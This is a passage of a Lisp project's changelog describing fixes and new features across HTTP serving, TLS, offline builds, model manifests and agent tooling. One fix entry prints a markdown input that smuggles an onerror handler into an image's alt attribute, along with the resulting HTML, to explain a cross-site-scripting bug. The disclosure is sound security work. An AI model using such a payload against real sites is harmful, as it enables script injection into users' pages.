  client read the chunk-size lines as part of the body. For an HTTP/1.0 request the head now
  has no `Transfer-Encoding` and no `Content-Length`, the body is written as it is, and the
  connection closes after it, even when the request asked for keep-alive. A `HEAD` request
  over HTTP/1.0 to a streamed body gets the same head. HTTP/1.1 requests are chunked as
  before. An HTTP/1.0 client cannot tell a body that failed after its head from a complete
  one, because HTTP/1.0 has no way to mark the end other than closing; the failure is still
  logged. `hyperion/http1` exports `encode-head-close-delimited` and
  `encode-head-close-delimited-flat`, the encoders for that head.

- **`aion/oauth`'s `disconnect` deletes a stored token the store cannot read** (#1175). When
  `get-token` answers NIL for a row that is there, because the store's key was rotated or the row
  is damaged, `disconnect` used to skip `delete-token` as well as the revocation, so the row stayed
  and the user could not remove the connection. It now calls `delete-token` in every case, under
  the same refresh lock, and skips only the revocation request, which needs the token.

- **dokimasia's `:audit` and `:screenshot` steps now judge and capture the colours a page shows at
  rest in each colour scheme** (#1288). After switching the scheme they waited two animation
  frames, so on a page with CSS colour transitions, such as Bulma's links, axe-core read colours
  part way from the other scheme's, and a screenshot could show them. That could fail a page that
  passes at rest, or pass one that fails. The steps now turn CSS transitions and animations off
  for their whole run, with a constructed stylesheet that a Content-Security-Policy does not block,
  and turn them back on afterwards. An app's audit results and dark screenshots can change: on
  hyperion's active-search example, the light-then-dark audit reported 11 elements failing
  `color-contrast` in the dark scheme and now reports the one that fails at rest, `.subtitle`.

- **dokimasia's `:screenshot` step works in a suite that sets no `:mask` or `:mask-text`**
  (#1028). An empty list reached the page as `null`, and every screenshot in such a suite failed
  with `TypeError: sels is not iterable`. Suites that set `:mask` were not affected.

- **dokimasia's settle check no longer waits for a request of a page that a navigation replaced**
  (#1028). The browser sends no `Network.loadingFinished` or `Network.loadingFailed` for such a
  request, so a page replaced while its own `/favicon.ico` request was unanswered, as happens when
  a form's response redirects, failed the step with "the page did not settle within 10 seconds:
  1 request still in flight, such as .../favicon.ico". On `Page.frameNavigated`, the requests that
  the frame's earlier documents made are no longer counted as in flight.
- **dokimasia no longer fails every step against an app that has no `/favicon.ico`** (#1028).
  The browser asks for `/favicon.ico` by itself for a page that links no icon, and the 404 it got
  was logged as a network error, which failed the step. That log error is now listed in the
  report with `"ignored": true` and fails nothing. Nothing in the request's events says the
  browser made it, so dokimasia reads the page: when the page has a `<link rel="icon">`, a
  missing `/favicon.ico` or any other missing icon still fails the step. A response of 500 or
  more for `/favicon.ico` also still fails it.

- **`hyperion/server-uv`'s `upgraded-wait-writable` signals `upgraded-closed` when its timeout
  runs out.** It could instead signal a `simple-error`, "The current thread is not holding" the
  connection's mutex, the same defect as in `aion/cdp` below. It now waits through
  `aion/dynamic:timed-wait` (#1267).

- **An `aion/cdp` command or event wait that times out signals `cdp-timeout`.** It could instead
  signal a `simple-error`, "The current thread is not holding" the `aion/cdp state` mutex,
  because `sb-thread:condition-wait` returns without the mutex when it times out and the wait
  loop then waited again or released it. This affected `send`, `evaluate`, `navigate`, the other
  commands, and `new-page`'s connection handshake. The waits now go through `%wait-on`, which
  takes the mutex back (#1028).

- **hyperion/server: `start`'s readiness check no longer reads stale octets after a failed
  receive on Windows** (#1259). SBCL on Windows can return a count of 4294967295, recv's -1, from
  `sb-bsd-sockets:socket-receive` instead of signalling. The check read that as data and added up
  to 1024 octets left over from its previous receive to the reply in which it looks for its
  nonce. A count that is not between 1 and the buffer's length now ends the read. Nothing an app
  calls changes.

- **`scripts/build-libuv.lisp` refuses before downloading when a Unix machine has no C compiler**,
  as it already did on Windows, and on macOS counts the Xcode Command Line Tools as the compiler,
  so it no longer runs the `/usr/bin/cc` stub, which opens an installer dialog. The libuv
  build, and the libgit2, mbedTLS and SQLite builds, no longer print
  `INFO: Could not find files for the given pattern(s).` on Windows when `where.exe` looks for a
  program that is not there (#504). The `aion/uv` error for a libuv it cannot load names the
  Ouranos checkout to run setup or `build-libuv.lisp` in, and `cons init --template web` says
  that the app needs libuv and that setup builds it.
- **`scripts/setup.sh` adds Quicklisp to `~/.sbclrc` when it installs Quicklisp itself**
  (#1213). Before this, a fresh setup left a plain `sbcl` session without the `ql` package, and a
  developer had to load `~/quicklisp/setup.lisp` and call `ql:add-to-init-file` by hand. Setup
  prints which init file it wrote. When Quicklisp was already installed, or with `--ci`, it does
  not touch `~/.sbclrc`. On a fresh install it appends Quicklisp's standard block to an existing
  `~/.sbclrc`, unless that file already makes a plain `sbcl` load Quicklisp. If writing the file
  fails, for example because it is read-only, setup prints a warning and the manual fix and
  carries on. The doctor (`setup.sh --check`, and the check at the end of every setup) now
  prints a WARN, not a failure, when a plain `sbcl` does not load Quicklisp. `scripts/setup.ps1`
  does the same since #1217, in the next entry.
- **`scripts/setup.ps1` adds Quicklisp to the SBCL init file when it installs Quicklisp itself**
  (#1217), as `setup.sh` does since #1213. Before this, a fresh setup on Windows left a plain
  `sbcl` session without the `ql` package, and a developer had to load `quicklisp\setup.lisp`
  and call `ql:add-to-init-file` by hand. The init file is `.sbclrc` in the home directory SBCL
  uses, which is `%HOME%` when that is set and the user profile otherwise; setup prints which
  file it wrote. When Quicklisp was already installed, or with `-CI`, setup does not touch the
  init file. On a fresh install it appends Quicklisp's standard block to an existing init file,
  unless that file already makes a plain `sbcl` load Quicklisp. If writing the file fails, for
  example because it is read-only, setup prints a warning and the manual fix and carries on.
  `setup.ps1 -Check` now prints a WARN, not a failure, when a plain `sbcl` does not load
  Quicklisp, and does not print it with `-CI`.
- **A sync no longer waits for `embed-pending` or `contextualize-pending` to finish** (#1194).
  Both held the corpus lock across every provider call, so `praxeon/retrieval:sync-document` and
  `sync-corpus` on the same corpus waited for the whole rebuild, which for a few thousand chunks
  is minutes; on Postgres the lock is an advisory lock, so other processes waited too. They now
  take the corpus lock only to read each batch and to write it, and call the provider with it
  released. The writes were already guarded, so a chunk a sync changes during the call is not
  written and is done on the next run. Two runs on one corpus still run one at a time, under a
  new lock, `praxeon/retrieval:with-corpus-run-lock`, which syncs do not take, so they do not pay
  for the same chunks twice. On Postgres it is a second advisory key per corpus.
- **`send-request :deadline` sends a multipart alist as multipart, and follows a redirect
  without reading its body** (#1178). Both affected only requests made with `:deadline`, which
  go over a connection this client opens itself, and arrived with it in #1162:
  - an alist with a `Content-Type` beginning `multipart/`, or with no `Content-Type` and a
    pathname value, was sent form-encoded under the multipart type, so the server received
    `field=value`. It is now encoded as multipart with a boundary, as dexador encodes it without
    `:deadline`. The same writer serves `fetch-public` and `open-response-stream`, so a
    multipart alist sent through those is now encoded correctly too;
  - with no `max-body-bytes`, a redirect's whole body was read before the redirect was
    followed, so a `3xx` whose body was slow or never came held the call until the read timeout
    and failed it without requesting its `Location`. A followed redirect's body is now closed
    unread, and only the final response's body is read.
- **`reinitialize-instance` on an S3 blob store stores the endpoint trimmed, as `make-s3-store`
  does** (#1151). It used to check trimmed copies of `:endpoint` and keep the value as given, so
  `(reinitialize-instance store :endpoint " 127.0.0.1:9000 ")` passed its checks and every URL
  `hermes/blob` then built had the spaces in it. Both now trim spaces, tabs, carriage returns and
  newlines. A side effect: reinitializing with a tab-padded endpoint used to be refused as
  whitespace while `make-s3-store` accepted the same value; both accept it now.
- **The refusal for a bracketed IPv6 host no longer advises writing the address without
  brackets** (#1151). `aion/http-client:credential-url-refusal` said to, but a `hermes/blob` S3
  endpoint refuses the unbracketed form too, so following the advice for `[::1]:9000` produced a
  second error. It now recommends a name that resolves to the address, or an IPv4 address. Code
  that matches on the phrase "bracketed IPv6 address" is unaffected; the sentence after it changed.
- **`hyperion/markdown:render` no longer lets an image inside an image's alt text add attributes
  to the outer `img`** (#1132). An app rendering untrusted markdown **with the default options**
  was affected, so this is a fix to behaviour that shipped, not to the new untrusted mode. 3bmd
  renders an image's alt label to HTML and writes the result into `alt="..."` without escaping
  it, so a nested element put its own markup inside the attribute, the attribute ended at that
  markup's first quote, and the rest was read as attributes of the outer `img`. The input

  ```
  ![![x](onerror=alert(1))](outer.png)
  ```

  produced `<img src="outer.png" alt="<img src="onerror=alert(1)" alt="x" />" />`, which gives
  the outer image an `onerror` attribute with the unquoted value `alert(1)`; the relative source
  passes the URL check, and the outer image's source then fails to load, which runs the handler.
  An emitted image's alt label is now reduced to text and entities, with any nested image or link
  contributing the text of its label and never its URL. `%label-text` does the reduction. **What
  an `alt` value looks like now**, since an attribute cannot hold markup:

  - plain text, and an entity such as `&copy;`, are unchanged;
  - emphasis, code and any other nested markup become the text inside them, so an alt label
    written `a *b*` gives `alt="a b"` where it gave `alt="a <em>b</em>"`;
  - a nested image or link becomes the text of its label, and its URL does not appear;
  - a hard line break becomes a space, so the words around it stay separate words. It wrote a
    literal `<br/>` into the attribute before.

### Added

- **`deploy/llama-server/` builds llama.cpp's `llama-server` for CPU from the release in the new
  `llama-cpp.pin`, as an image for Praxeon's offline deployment, with an Iron Bank
  `hardening_manifest.yaml`** (#1462). Its README says how to build and run it.
  - It is built without the RPC backend, HTTPS, the chat UI or `llama-connect`. It runs on UBI 9
    minimal as user 1001, with a read-only root filesystem. It starts llama-server with
    `--offline --no-ui --no-slots`.
  - The build refuses llama.cpp's archive unless its files hash to the pin's `tree` line.
  - `deploy/llama-server/fetch-sources.sh DIR` fetches and checks the archive for
    `scripts/hardening-manifest.lisp`, which now also accepts a manifest whose section reads
    `resources: []`.
  - `.github/workflows/praxeon-image.yml` gains a `llama-server` job. With no network, the image
    loads a small model and answers a completion request.

- **The Praxeon service image's program prints the SBCL that built it as its first line**
  (`praxeon-service: built with SBCL 2.6.11`), and the image job checks it against `sbcl.pin`. The
  job also checks that the runtime image holds no SBCL and no `/build` (#1462).

- **`deploy/praxeon-service/` builds the Praxeon offline service image from a `Dockerfile` with an
  Iron Bank `hardening_manifest.yaml`** (#1462). Its README says how to build and check it.
  - The image is built on UBI 9 and runs on UBI 9 minimal, as user 1001, with a read-only root
    filesystem. Its bill of materials is `/usr/share/praxeon/sbom.cdx.json`.
  - Until the service exists (#1517), the program the image runs makes its startup checks and
    exits. It refuses to start when:
    - `PRAXEON_OFFLINE` is off (exit 2);
    - `PRAXEON_MODEL_MANIFEST` is unset, or the model files do not match it (exit 3);
    - a provider's host is not allowed (exit 4);
    - a provider cannot be made (exit 5).
  - `scripts/offline-sources.lisp` now writes `URLS`, the URL each file came from, alongside
    `SHA256SUMS`. Both list only the files that run checked. Quicklisp's `http://` URLs are
    recorded and fetched as `https://`.
  - `scripts/offline-sources.lisp --sbcl-from-source DIR` fetches what is needed to build SBCL in
    place of the pinned binary, for a system whose glibc is older than 2.38.
  - `scripts/hardening-manifest.lisp SOURCES-DIR MANIFEST` exits 1 when the manifest's `resources:`
    differ from those files; `--write` rewrites them.
  - `.github/workflows/praxeon-image.yml` builds and checks the image on pull requests that touch
    `deploy/`, weekly, and when dispatched.

- **SBCL can be built without network from GitHub's archive of the pinned commit:
  `scripts/build-sbcl.sh --source-archive FILE`** (#1462). `sbcl.pin` gains:
  - `tree`, the commit's tree id. The extracted files must hash to it.
  - `xc-host-version`, `xc-host-url` and `xc-host-sha256`: SBCL 2.5.5's binary, which runs on
    glibc 2.34 and compiles the first build. The pinned 2.6.11 binary needs glibc 2.38.

- **`scripts/setup.sh` stops with the loader's message when the SBCL it installed cannot run** (#1462).
  For example, a binary that needs a newer glibc. Before this, the first message came from the
  Quicklisp step and blamed `client-info.sexp`.

- **`coalton.pin` gains a `commit` line, the full id its `sha` abbreviates, and a `tree` line,
  that commit's git tree id** (#1462). Coalton extracted from GitHub's archive of the commit, which
  has no git history, is accepted when its files hash to `tree`, computed by the new
  `scripts/tree-id.sh DIR`. `scripts/check-coalton.lisp`, `scripts/coalton-pin.sh` and
  `setup.sh`'s doctor accept such a Coalton, where they reported a missing or non-git checkout
  before. With a git checkout, `check-coalton.lisp`, `coalton-pin.sh` and `coalton-pin.ps1` fail when
  `commit` or `tree` is not the full id or the tree of the commit `sha` names. When adopting a new
  Coalton, update all three lines.

- **`praxeon/mcp-server`: an MCP server over stdio that offers an agent's means as tools to an MCP
  host, such as the Claude Code CLI** (#1536, part of #1534). New opt-in system; nothing changes
  for an app that does not load it.
  - `make-server` takes the agent and `:only`, a list of means names or `:all`, which is required.
    A name that is not registered, or that `:permit` does not allow, signals an error.
    `:principal` is bound as `praxeon/actor:*principal*` for each call. `:on-hold` decides calls
    to means registered with `:confirm`; without it, or without a principal, those calls are not
    run.
  - `serve-stdio` answers on the process's stdin and stdout until stdin ends; `serve` takes any
    pair of streams. Both protocol eras that `praxeon/mcp`'s client speaks are answered:
    `server/discover` with 2026-07-28, and `initialize` with 2025-11-25, 2025-06-18 or
    2025-03-26.
  - Each `tools/call` gets the rules of a turn: a means with `:requires-user-intent` is refused
    once a means registered `:untrusted`, or one that called `mark-untrusted`, has run;
    `:allow` and `:max-per-turn` are checked. All calls a server answers count as one turn
    until the app calls `new-turn`; `server-untrusted-p` reports the state. A refused call
    reaches the host as a tool result with `isError` set.
  - While such a call is decided and run, `praxeon/actor:turn-urls` and `turn-untrusted-p`
    answer from the server's calls, not from the agent's history. So a URL a search returned
    earlier in the same turn passes `praxeon/web-page:user-or-search-urls`.
  - `tools/list` checks each means against `:permit` when it is asked, so a means the permit no
    longer allows is not listed. A message without `"jsonrpc": "2.0"` gets Invalid Request. A
    `tools/call` whose `arguments` is present and is neither an object nor null gets Invalid
    params (-32602), and nothing runs.
  - The log records the tool name, outcome and duration of each call, never its arguments or
    result.
  - New in `praxeon/actor`: `make-call-guard`, `call-guard-untrusted-p` and `run-guarded-call`,
    which run one call that arrived outside a model turn under those rules, and the reader
    `means-entry-schema`.

- **`praxeon/agent-backend`: a protocol for agents whose loop runs in another process, and the
  Claude Code CLI as its first backend, on the user's own Claude login or on an API key**
  (part of #1534). New opt-in system; nothing changes for an app that does not load it.
  - The protocol names no vendor:
    - `backend-status` returns a `status`, with `status-state` (`:not-installed`,
      `:logged-out`, `:ready` or `:unknown`) and `status-version`.
    - `open-session`, and `send-turn`, which returns a `turn-result`. The result holds the
      answer, the structured record, the session id, the turn's own token counts and its cost
      at list price.
    - `cancel-session-turn`, `session-id` and `close-session`.
    - `make-status` and `make-turn-result`, for a backend's own code.
    - `first-ready-backend`, which takes backends in the app's order and signals
      `no-backend-ready` when none is ready.
  - Failures are conditions under `backend-error`: `backend-not-installed`,
    `backend-not-logged-in`, `backend-usage-limit` (with `backend-usage-limit-resets-at`),
    `backend-auth-mismatch`, `backend-option-unsupported` and `backend-turn-failed` (with
    `backend-turn-failed-reason`).
  - `praxeon/agent-backend/claude:make-claude-backend` runs `claude -p` with stream-json input
    and output, one process per session. `:auth` chooses the credential:
    - `:subscription` uses the login the user made in the CLI's own sign-in flow. The CLI gets
      no `ANTHROPIC_API_KEY`, and praxeon never reads or stores the login.
      `backend-status` asks `claude auth status --json` and reads only `loggedIn`.
    - `:api-key` uses an Anthropic key the app supplies, passed in `ANTHROPIC_API_KEY`.
  - Either way, none of this process's other `ANTHROPIC_*` or `CLAUDE_CODE_*` variables reach
    the CLI. When the CLI reports that it is about to use a credential other than the one
    `:auth` names, the session ends with `backend-auth-mismatch` before the model is called.
  - The CLI gets no built-in tools, no user settings or hooks, and no MCP servers except the
    session's `:mcp-servers`, and it may call only `:allowed-tools`.
  - A CLI that is not signed in signals `backend-not-logged-in`.
  - A turn's tool calls, tool results, text pieces, rate-limit reports and token counts are
    emitted as `praxeon/event` events: `:tool-call`, `:tool-result`, `:text-delta`,
    `:rate-limit`, `:usage`, and `:backend-session` when the CLI starts. The log records a
    turn's duration and step count, never its text.

- **An offline build on Linux: `OURANOS_SOURCES_DIR` makes `scripts/setup.sh`, the native build
  scripts and Quicklisp take every file from one directory and download nothing** (#1469).
  `scripts/offline-sources.lisp DIR`, run once on a machine with network, fills the directory:
  - the SBCL tarball;
  - Quicklisp's client and the pinned dist's index files;
  - the Quicklisp release archives the tree needs;
  - Coalton at the pinned commit, as GitHub's archive of that commit, accepted only if its files
    hash to `coalton.pin`'s new `tree` line (#1462);
  - the libuv, mbedTLS, libgit2 and SQLite source tarballs.

  It writes `SHA256SUMS`, which lists every file with its SHA-256. With the setting set, a missing
  file stops the build with a message naming it, and each file is checked against its pin as a
  download is. `setup.sh` installs no system packages in this mode. It also puts
  `scripts/quicklisp-sources-dir.lisp` into Quicklisp's `local-init/`, so later Quicklisp
  downloads, including bootstrap's and the gate's, come from the directory too. While the setting
  is unset, that file lets Quicklisp download as before. `scripts/versions.env` gains
  `QUICKLISP_CLIENT_VERSION`, `QUICKLISP_CLIENT_INFO_SHA256`, `QUICKLISP_DISTINFO_SHA256`,
  `QUICKLISP_RELEASES_SHA256` and `QUICKLISP_SYSTEMS_SHA256`. When unset, nothing changes.

- **Each release tag `v<version>` gets its source published as
  `ouranos-<version>.tar.gz`, with `ouranos-<version>.tar.gz.sha256`, on the tag's GitHub
  release** (#1468). The URL is
  `https://github.com/codelisperer/ouranos/releases/download/v<version>/ouranos-<version>.tar.gz`.
  `scripts/source-tarball.sh <tag>` builds the same bytes from the tag, so anyone can check a
  download against it. An app or an image build that has to fetch Ouranos by URL and checksum,
  instead of cloning it, can use these files. `.github/workflows/release-source.yml` publishes
  them when a tag is pushed, after rebuilding the file from a second clone.

- **`aion/random` can draw from OpenSSL's `RAND_bytes`, for FIPS deployments** (#1484).
  - `(aion/random/openssl:use-openssl-random)` makes `random-octets`, `random-hex` and
    `random-integer` draw from `RAND_bytes`. On a host in FIPS mode, that is the validated
    module's DRBG.
  - With `:require-fips t`, it refuses unless `openssl-fips-enabled-p` is true.
  - It loads libcrypto when called. `AION_LIBCRYPTO` or `:library` names the file to load.
    Every OpenSSL function is looked up in that file, even when another OpenSSL, such as
    cl+ssl's, is already loaded in the process.
  - An executable saved with `save-lisp-and-die` after `use-openssl-random` keeps working: the
    function addresses are dropped when the image starts and looked up again in the libcrypto
    loaded then, by a function in `sb-ext:*init-hooks*`.
  - The new system is `aion/random/openssl`. Nothing loads it by default, and `aion/random`
    still needs no OpenSSL.
  - New in `aion/random`:
    - `random-source` names the source in use: `:os` by default.
    - `use-random-source` installs another source.
    - `random-source-failed` is signalled when a source fails or returns anything but the
      octets asked for. There is no fallback to another source and no shorter result.

- **`praxeon/llm` can rerank with Hugging Face's Text Embeddings Inference, on your own machine or
  network: `PRAXEON_RERANK_IMPL=tei`** (#1456).
  - The server's address is `PRAXEON_TEI_BASE_URL` (default `http://127.0.0.1:3000`).
    `PRAXEON_RERANK_BASE_URL` and `PRAXEON_<ROLE>_RERANK_BASE_URL` come first, as for Voyage.
  - No key or model is needed, in offline mode too. A key in `PRAXEON_RERANK_API_KEY` or
    `PRAXEON_TEI_API_KEY` is sent as a Bearer token. A model in `PRAXEON_RERANK_MODEL` or
    `PRAXEON_TEI_RERANK_MODEL` is used in logs only.
  - With `PRAXEON_OFFLINE=1`, a `tei-reranker` whose base URL is neither loopback nor named in
    `PRAXEON_OFFLINE_HOSTS` is refused when it is made, with `offline-host-refused`, as the other
    providers are.
  - The new class is `praxeon/llm:tei-reranker`, with `tei-reranker-max-documents`. It posts
    `query` and `texts` to `<base>/rerank`, with `truncate: false` so that the server refuses
    an over-long document instead of scoring its beginning, and sends at most 32 documents per
    request, the server's default limit.
  - `tei-reranker` and `voyage-reranker` now check each request's reply against the documents
    in that request before combining requests, and signal `deliberation-failure` for an index
    outside it. Before, `voyage-reranker` checked only the combined ranking, which a reply with
    wrong indexes in two requests could pass.

- **`scripts/setup.ps1` can provision SBCL without downloading it** (#1216), as `setup.sh`
  already can, for a machine where SourceForge refuses SBCL downloads.
  - `-SbclMsi FILE` installs SBCL from an MSI you already have. setup checks FILE against
    `SBCL_SHA256_X86_64_WINDOWS` or `SBCL_SHA256_ARM64_WINDOWS` in `scripts/versions.env` before
    msiexec runs. On a mismatch it stops, prints both checksums and leaves the file where it is.
    Nothing is downloaded for SBCL. When the pinned SBCL is installed already, FILE is not used;
    when another version is installed, setup stops and says to uninstall it first.
  - `-UseInstalledSbcl` never downloads or installs SBCL. setup uses the installed one only when
    its `--version` is exactly `SBCL_VERSION`, and otherwise stops with the pinned and the found
    version.
  - The two options together are refused, with exit code 2. Without either, setup behaves as
    before.

- **`praxeon/docs/licence-policy.md` states which licences, models and programs the offline
  service may ship and load** (#1464). It lists the components of the `praxeon/tika` and
  `praxeon/web` dependency graphs that the planned CI check could not pass today: seven LLGPL
  libraries reached through `spinneret`, and systems that declare no `:license` or a permissive
  licence the policy does not name. It also notes that `clack` loads `swank`.

- **`praxeon/models`: a model manifest, checked at startup** (#1458). An offline deployment lists
  every model file in an s-expression file named by `PRAXEON_MODEL_MANIFEST`, with its role, path,
  size, SHA-256, source, revision, licence, origin and origin record. At startup,
  `praxeon/models:verify-model-manifest-from-env` (or `verify-model-manifest`) checks each file's
  size and SHA-256. It signals `unlisted-model-file` for a file in the model directory
  (`PRAXEON_MODEL_DIR`, or the manifest's own directory) that the manifest does not list, and
  `model-file-mismatch` for a missing file, a wrong size or a wrong digest. A malformed manifest,
  or one followed by anything but comments and whitespace, signals `model-manifest-invalid`.
  - Once verified, `praxeon/retrieval:deriver-of` adds the embedding file's digest to the
    deriver, as `<model>/<width>/sha256:<digest>`. Existing embeddings of that model are made
    again once, the first time a corpus is embedded after a manifest is introduced. The digests
    are in `praxeon/llm:model-file-digest`, set by `praxeon/llm:set-model-file-digests`.
- **`aion/evp`: SHA-256 computed by the system's OpenSSL 3 libcrypto** (#1458, #1463), for a hash
  that decides something, so that it is inside a FIPS 140-3 boundary. It exports `sha256`,
  `file-sha256`, which reads a file in fixed-size blocks and returns the digest and the bytes
  read, `fips-enabled-p` and `libcrypto-version`. libcrypto is loaded on the first call:
  `libcrypto.so.3` on Linux, Homebrew's OpenSSL 3 on macOS, `libcrypto-3-x64.dll` on Windows.
  Without it, a call signals `aion/evp:evp-unavailable`.

- **`hyperion/assets` vendors htmx's SSE extension, `htmx-ext-sse` 2.2.4, as `:htmx-sse`**
  (#1479). `(hyperion/assets:url :htmx-sse)` gives its fingerprinted URL. A page that loads it
  after htmx follows a `hyperion/sse:sse-response` stream with the attributes `hx-ext="sse"`,
  `sse-connect`, `sse-swap` and `hx-trigger="sse:<event>"`, and no JavaScript of its own. An
  app that wrote its own `EventSource` code, or Parenscript that calls `htmx.trigger` for each
  event, can replace it with these attributes. The file is pinned in
  `hyperion/assets/vendor/ASSETS.pin` and checked by `scripts/check-assets.lisp`. The hyperion
  user guide has a section, "A page that updates itself: `hyperion/sse` with htmx's SSE
  extension", which says how many workers a server needs for open pages, when to subscribe
  with `:from :end`, and that each record's data is inserted as HTML.

- **hyperion/server-uv serves HTTPS with one certificate: `start` takes `:tls`** (#125). Load the
  opt-in system `hyperion/server-uv/tls`, make a set with
  `hyperion/server-uv/tls:make-certificate-set`, and pass it as `:tls`:
  - **The certificate and the key.** `:certificate` is a pathname or octets, PEM or DER. `:key` is
    a pathname, octets, or an `aion/secret:secret` holding the PEM text, such as
    `hades/credentials:fetch-credential` returns. A DER key is given as a pathname or octets.
  - **Refusals.** A key that is not the leaf certificate's key, or a leaf that has expired, is
    refused with `certificate-set-error`, which says why.
  - **Ownership.** The server owns the set once `start` returns, and `stop` frees it.
  - **Protocol.** TLS 1.2 is the minimum and 1.3 is enabled, renegotiation is off, and ALPN
    accepts only `http/1.1`.
  - **Handshake timeout.** A handshake that has not finished within
    `*handshake-timeout-ms*` (10000; read when `start` is called) ends the connection. Once the
    handshake finishes, the server's idle clock (`*keep-alive-timeout-ms*`) starts, so a client
    that finishes the handshake and sends no request is closed like an idle keep-alive one.
  - **Failures after the handshake.** A record the server cannot decrypt ends the connection
    after the alert is sent, or after `*handshake-timeout-ms*` when the alert cannot be sent
    because the client has stopped reading and earlier writes are still queued.
  - **Closing.** A client's close_notify is answered with the server's close_notify before the
    connection closes.
  - **Logging.** A failed handshake is logged at info with the count of failures, mbedTLS's
    description of the error and the remote address, never certificate or key material. A
    record that fails after the handshake is logged the same way, with its own count.
  - **Report.** `server-tls-report` returns where the certificate and key came from, the SHA-256
    of the certificate file and of the leaf, the leaf's validity, the counts of completed,
    failed and timed-out handshakes, and `:record-failures`, the count of connections ended by
    a record that failed after the handshake.
  - **Client certificates (mutual TLS, over #1452's `aion/tls`).** `make-certificate-set` takes
    `:client-ca`, the CA certificates that may issue client certificates, as a pathname or
    octets. With it the server requires every client to present a certificate that verifies
    against them; a client without one is refused at the handshake, counted and logged, and the
    app is not called. `:client-crl` (a pathname or octets) refuses certificates listed on it.
    `:verify-client`, a function of the client's chain (DER octet vectors, the leaf first), runs
    after those checks on the connection's loop thread and admits the client by returning true;
    returning NIL or signalling refuses it. `:client-crl` and `:verify-client` are refused
    without `:client-ca`. The report adds `:client-certificates` (`:required` or `:none`),
    `:client-ca-source`, `:client-ca-sha256`, `:client-crl-sha256` and `:verify-client`.
  - **The env of a request served over TLS** has `:url-scheme "https"`, and
    `:tls-client-certificate` (the client's leaf certificate as DER octets) and
    `:tls-client-subject` (its subject, such as `"CN=device one, O=Example"`), which are NIL when
    the set has no `:client-ca`. `aion/tls:certificate-serial` reads the serial from the DER. A
    server without `:tls` adds none of these keys, as before.
  - **A certificate for each name a client asks for (SNI).** `make-certificate-set` takes
    `:names`, a list of entries `(names :certificate C :key K :password P)`, where `names` is a
    host name or a list of them and C, K and P are as for the default certificate. A client
    whose ClientHello names one of them gets that entry's certificate. Names match without
    regard to case, a name given exactly wins over a wildcard, and a wildcard such as
    `*.example.com` covers one more label, so it matches `a.example.com` and not `example.com`
    or `a.b.example.com`. A client that sends no name, such as one connecting by IP address,
    gets the default certificate. `:sni-unknown` decides what a client whose name matches no
    entry gets: `:default`, the default, serves the default certificate; `:refuse` ends the
    handshake with the unrecognized_name alert, counted and logged as a failed handshake. Under
    `:refuse`, list the default certificate's own names in an entry too, or they are refused.
    Each entry is checked like the default certificate, and a name in two entries, an IP
    address, a wildcard with fewer than two labels after it, or `:sni-unknown :refuse` without
    `:names` is refused with `certificate-set-error`. The report adds `:names`, one plist per
    entry with its names and the same provenance keys as the default certificate,
    `:sni-unknown`, and `:unknown-names`, the count of handshakes whose name matched no entry.
    The names clients ask for are never logged or kept.
  - **Replacing the certificates of a running server.** `(reload-certificates server set)`
    makes the server give `set`, made by `make-certificate-set`, to every connection it accepts
    from then on, on all its loops, without a restart. Connections already open keep the set
    they were accepted with and are not interrupted, and the replaced set is freed when its last
    connection ends. A set with a certificate that has expired by the reload, a set already
    given to a server, a freed set, or anything that is not a set is refused with
    `certificate-set-error` and its reason, and the server goes on serving the set it had; a key
    that is not its certificate's key is already refused by `make-certificate-set`. The server
    owns the new set, and `stop` frees it. `server-tls-report` reports the set new connections
    get, so its counts start at 0 after a reload. Each reload is logged at info with the old and
    new leaf fingerprints. A reload on a server that has stopped is refused. A certificate set
    serves one server: `start` refuses a set already given to a server, and a `start` that
    signals gives the set back to the caller (through the new generic
    `hyperion/server-uv:tls-unclaim`), who may start another server with it.
  - **New in `aion/tls`:**
    - `make-server-config` and `make-client-config` take `:alpn`, read back with
      `config-alpn`;
    - `make-server-config` takes `:server-name`, a function of the name a client asks for in
      its ClientHello that returns a certificate chain and its key to present for that
      handshake, NIL for the config's own, or `:refuse` to end the handshake with the
      unrecognized_name alert. It is called once per handshake, also when a TLS 1.3
      HelloRetryRequest makes the client send a second ClientHello;
    - `engine-alpn-protocol` returns the protocol a handshake agreed on;
    - `certificate-validity` reads a certificate's dates from its DER;
    - every config turns renegotiation off explicitly.
  - **For other transports.** `hyperion/server-uv` exports its transport protocol:
    - the class `transport`;
    - `transport-write`, `transport-receive`, `transport-saturated-p`,
      `transport-shutdown-write`, `transport-free`, `transport-attach` and `transport-env`.
      `transport-receive` returns an empty vector to say that the connection is ready for a
      request, which starts the server's idle clock;
    - `server-tls`.

- **aion/uv/net: a connection has a `connection-data` slot for the code that owns it** (#125).
  Nothing in `aion/uv/net` reads or sets it. `hyperion/server-uv` keeps each connection's
  transport there: every octet the server sends or receives now goes through that transport,
  which for a server without TLS passes the bytes to `aion/uv/net` unchanged. This is the first
  step towards `:tls` on `hyperion/server-uv:start`; a server's behaviour does not change.

- **`aion/tls` supports mutual TLS: a server can require a client certificate, and a client can
  present one** (#1452).
  - `make-server-config` takes `:client-ca`, a `certificate-chain` of the CA certificates that may
    issue client certificates. With it the server requires a client certificate that verifies
    against them, is in date, and allows client authentication. Without it the server asks for no
    client certificate, as before.
  - `make-server-config` also takes `:client-crl`, the octets of one or more CRLs in PEM or DER,
    and `:verify-client`, a function of the client's chain (a list of DER octet vectors, the leaf
    first) that runs after the CA and CRL checks and accepts by returning true. Both are refused
    without `:client-ca`.
  - `make-client-config` takes `:own-chain` and `:own-key`, the certificate and key the client
    presents. They must be given together, and a key that is not the certificate's is refused.
    `make-verifying-client-config` cannot present a client certificate: its verifier runs after
    the handshake, when the certificate would already have gone to a server the verifier might
    then refuse.
  - New functions: `certificate-subject` (the subject name as a string, such as
    `"CN=client one, O=aion tests"`, of any length; one longer than 1023 characters signalled
    before #125's review) and `certificate-serial` (the serial's octets), both on one
    DER certificate such as an element of `engine-peer-certificate-chain-der`; and
    `certificate-allows-usage-p`, which reads a certificate's extended key usage.
  - `issue-certificate` takes `:extended-key-usage`, a list of `:server-auth` and `:client-auth`.
    Without it no extended key usage extension is written, as before.
  - Three changes to existing behaviour. A CA certificate from `issue-certificate :ca t` now also
    has the cRLSign key usage, because mbedTLS refuses a CRL signed by a CA without it. And
    `engine-handshake` now signals `tls-verify-error`, a subtype of `tls-error`, rather than plain
    `tls-error` when a server got no client certificate or a certificate's extended key usage does
    not allow its use; a handler for `tls-error` still catches both. And when the function of a
    `make-verifying-client-config` or the server's `:verify-client` refuses a chain, the engine's
    output now holds a fatal bad_certificate alert, so the peer's next read fails instead of
    waiting for data.
